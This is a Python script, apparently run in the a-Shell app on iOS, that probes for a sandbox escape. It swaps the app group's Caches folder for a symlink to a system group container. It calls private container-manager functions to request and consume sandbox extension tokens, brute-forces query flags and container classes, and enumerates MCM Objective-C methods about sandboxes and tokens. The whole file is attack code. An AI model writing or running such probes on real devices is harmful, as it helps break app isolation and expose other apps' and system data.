#!/usr/bin/env python3
# wqfiles_port.py v8 — follow symlink, flag combos, class scan, MCM method enum
import os, sys, ctypes

def p(*a): print(*a, flush=True)

TARGET = "/private/var/containers/Shared/SystemGroup"
GROUP_CONTAINER = "/private/var/mobile/Containers/Shared/AppGroup/92AF9389-16DE-4834-9D32-9B32AB0F8639"
CACHES = f"{GROUP_CONTAINER}/Library/Caches"
GROUP_ID = "group.AsheKube.a-Shell"

def main():
    p("=== v8 ===")

    # 1. Trạng thái symlink hiện tại
    p("\n[1] Symlink state:")
    p(f"    caches: {CACHES}")
    p(f"    islink: {os.path.islink(CACHES)}")
    p(f"    exists: {os.path.exists(CACHES)}")
    if os.path.islink(CACHES):
        p(f"    current target: {os.readlink(CACHES)}")

    # 2. Đổi symlink sang target thật
    p(f"\n[2] Đổi symlink -> {TARGET}")
    try:
        if os.path.islink(CACHES):
            os.unlink(CACHES)
        elif os.path.exists(CACHES):
            import shutil
            if os.path.isdir(CACHES): shutil.rmtree(CACHES)
            else: os.unlink(CACHES)
        os.symlink(TARGET, CACHES)
        p("    symlink OK")
    except Exception as e:
        p(f"    err: {e}")

    # 3. Load libs
    cm = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    sb = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib")
    cf = ctypes.CDLL("/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation")

    cm.container_query_create.restype = ctypes.c_void_p
    cm.container_query_create.argtypes = []
    cm.container_query_set_class.restype = None
    cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint]
    cm.container_query_set_group_identifiers.restype = None
    cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    cm.container_query_get_single_result.restype = ctypes.c_void_p
    cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
    cm.container_query_free.restype = None
    cm.container_query_free.argtypes = [ctypes.c_void_p]
    cm.container_copy_path.restype = ctypes.c_char_p
    cm.container_copy_path.argtypes = [ctypes.c_void_p]
    cm.container_copy_sandbox_token.restype = ctypes.c_char_p
    cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
    cm.container_copy_from_path.restype = ctypes.c_void_p
    cm.container_copy_from_path.argtypes = [ctypes.c_char_p, ctypes.c_void_p]
    sb.sandbox_extension_consume.restype = ctypes.c_int64
    sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]

    for sym in ["container_query_set_global", "container_query_set_transient",
                "container_query_set_include_other_owners"]:
        if hasattr(cm, sym):
            fn = getattr(cm, sym)
            fn.restype = None
            fn.argtypes = [ctypes.c_void_p, ctypes.c_bool]
            p(f"    has {sym}: True")
        else:
            p(f"    has {sym}: False")

    # CF arr
    kCFStringEncodingUTF8 = 0x08000100
    cf.CFStringCreateWithCString.restype = ctypes.c_void_p
    cf.CFStringCreateWithCString.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_uint32]
    cf.CFArrayCreate.restype = ctypes.c_void_p
    cf.CFArrayCreate.argtypes = [ctypes.c_void_p, ctypes.POINTER(ctypes.c_void_p), ctypes.c_long, ctypes.c_void_p]
    cfstr = cf.CFStringCreateWithCString(None, GROUP_ID.encode(), kCFStringEncodingUTF8)
    arr_elems = (ctypes.c_void_p * 1)(cfstr)
    cfarr = cf.CFArrayCreate(None, arr_elems, 1, None)

    # 4. container_copy_from_path trên symlink
    p("\n[3] container_copy_from_path(CACHES symlink):")
    c = cm.container_copy_from_path(CACHES.encode(), None)
    p(f"    c={c}")
    if c:
        cp = cm.container_copy_path(c)
        p(f"    copy_path: {cp}")
        tok = cm.container_copy_sandbox_token(c)
        p(f"    token: {tok[:80] if tok else None}")
        if tok:
            h = sb.sandbox_extension_consume(tok)
            p(f"    handle: {h}")

    # 5. container_copy_from_path trên target trực tiếp
    p("\n[4] container_copy_from_path(TARGET):")
    c = cm.container_copy_from_path(TARGET.encode(), None)
    p(f"    c={c}")
    if c:
        cp = cm.container_copy_path(c)
        p(f"    copy_path: {cp}")
        tok = cm.container_copy_sandbox_token(c)
        p(f"    token: {tok[:80] if tok else None}")

    # 6. Query với flag combos
    p("\n[5] Query flag combos:")
    combos = [
        ("plain", False, False, False),
        ("global=1", True, False, False),
        ("transient=1", False, True, False),
        ("global=1,transient=1", True, True, False),
        ("include_other=1", False, False, True),
        ("global=1,include_other=1", True, False, True),
        ("all", True, True, True),
    ]
    for label, g, t, o in combos:
        q = cm.container_query_create()
        cm.container_query_set_class(q, 7)
        cm.container_query_set_group_identifiers(q, cfarr)
        if g and hasattr(cm, "container_query_set_global"): cm.container_query_set_global(q, True)
        if t and hasattr(cm, "container_query_set_transient"): cm.container_query_set_transient(q, True)
        if o and hasattr(cm, "container_query_set_include_other_owners"): cm.container_query_set_include_other_owners(q, True)
        r = cm.container_query_get_single_result(q)
        if r:
            cp = cm.container_copy_path(r)
            tok = cm.container_copy_sandbox_token(r)
            p(f"    {label}: path={cp}, token={tok[:40] if tok else None}")
        else:
            p(f"    {label}: no result")
        cm.container_query_free(q)

    # 7. Class scan (1-30)
    p("\n[6] Class scan 1-30:")
    for cls in range(1, 31):
        q = cm.container_query_create()
        cm.container_query_set_class(q, cls)
        cm.container_query_set_group_identifiers(q, cfarr)
        r = cm.container_query_get_single_result(q)
        if r:
            cp = cm.container_copy_path(r)
            p(f"    cls={cls}: path={cp}")
        cm.container_query_free(q)

    # 8. MCM method enumeration
    p("\n[7] MCM Obj-C methods (sandbox/token/extension):")
    objc = ctypes.CDLL("/usr/lib/libobjc.A.dylib")
    objc.objc_getClassList.restype = ctypes.c_int
    objc.objc_getClassList.argtypes = [ctypes.c_void_p, ctypes.c_int]
    objc.class_getName.restype = ctypes.c_char_p
    objc.class_getName.argtypes = [ctypes.c_void_p]
    objc.class_copyMethodList.restype = ctypes.c_void_p
    objc.class_copyMethodList.argtypes = [ctypes.c_void_p, ctypes.POINTER(ctypes.c_uint)]
    objc.method_getName.restype = ctypes.c_void_p
    objc.method_getName.argtypes = [ctypes.c_void_p]
    objc.sel_getName.restype = ctypes.c_char_p
    objc.sel_getName.argtypes = [ctypes.c_void_p]

    count = objc.objc_getClassList(None, 0)
    buf = (ctypes.c_void_p * count)()
    objc.objc_getClassList(buf, count)
    kws = ["sandbox", "token", "extension"]
    seen = set()
    for i in range(count):
        cls = buf[i]
        nm = objc.class_getName(cls)
        if not nm: continue
        n = nm.decode(errors="ignore")
        if not n.startswith("MCM"): continue
        mcount = ctypes.c_uint(0)
        mlist = objc.class_copyMethodList(cls, ctypes.byref(mcount))
        if not mlist: continue
        for j in range(mcount.value):
            m = ctypes.c_void_p.from_address(mlist + j * 8).value
            sel = objc.method_getName(m)
            selname = objc.sel_getName(sel)
            if selname:
                s = selname.decode(errors="ignore")
                if any(k in s.lower() for k in kws):
                    key = (n, s)
                    if key not in seen:
                        seen.add(key)
                        p(f"    {n}: -{s}")

    # 9. Thử listdir target
    p(f"\n[8] listdir {TARGET}:")
    try:
        items = os.listdir(TARGET)
        p(f"    OK: {len(items)} items")
        for it in items[:10]:
            p(f"      {it}")
    except Exception as e:
        p(f"    err: {e}")

    p("=== done ===")

if __name__ == "__main__":
    main()
